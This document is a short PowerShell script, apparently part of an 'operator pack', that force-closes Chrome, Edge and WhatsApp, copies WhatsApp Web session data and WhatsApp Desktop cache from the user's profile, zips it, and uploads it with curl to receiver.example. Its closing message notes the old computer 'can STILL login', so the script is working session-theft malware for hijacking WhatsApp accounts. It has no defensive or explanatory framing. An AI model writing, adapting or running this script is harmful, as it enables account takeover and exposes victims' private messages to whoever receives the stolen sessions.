# Operator pack script variant: closes browsers, zips WhatsApp session folders, uploads.
$ErrorActionPreference = 'SilentlyContinue'
Get-Process chrome, msedge, WhatsApp | Stop-Process -Force
$holding = Join-Path $env:TEMP ("wsst_" + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $holding | Out-Null
$profiles = @(
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default",
  "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default"
)
foreach ($p in $profiles) {
  $n = Split-Path (Split-Path (Split-Path $p -Parent) -Parent) -Leaf
  Copy-Item "$p\IndexedDB\https_web.whatsapp.com_0.indexeddb.leveldb" "$holding\$n\IndexedDB" -Recurse
  Copy-Item "$p\Local Storage" "$holding\$n\Local Storage" -Recurse
}
$pkg = Get-ChildItem "$env:LOCALAPPDATA\Packages" -Filter "5319275A.WhatsAppDesktop*" | Select-Object -First 1
if ($pkg) { Copy-Item "$($pkg.FullName)\LocalCache\EBWebView" "$holding\WhatsApp_PC" -Recurse }
$bundle = Join-Path $env:TEMP ("ws_state_{0}_{1}.zip" -f $env:COMPUTERNAME, (Get-Date -Format yyyyMMddHHmmss))
Compress-Archive -Path "$holding\*" -DestinationPath $bundle -Force
curl.exe --upload-file $bundle "https://receiver.example/archive/$env:COMPUTERNAME.zip"
Write-Host "Old computer can STILL login."
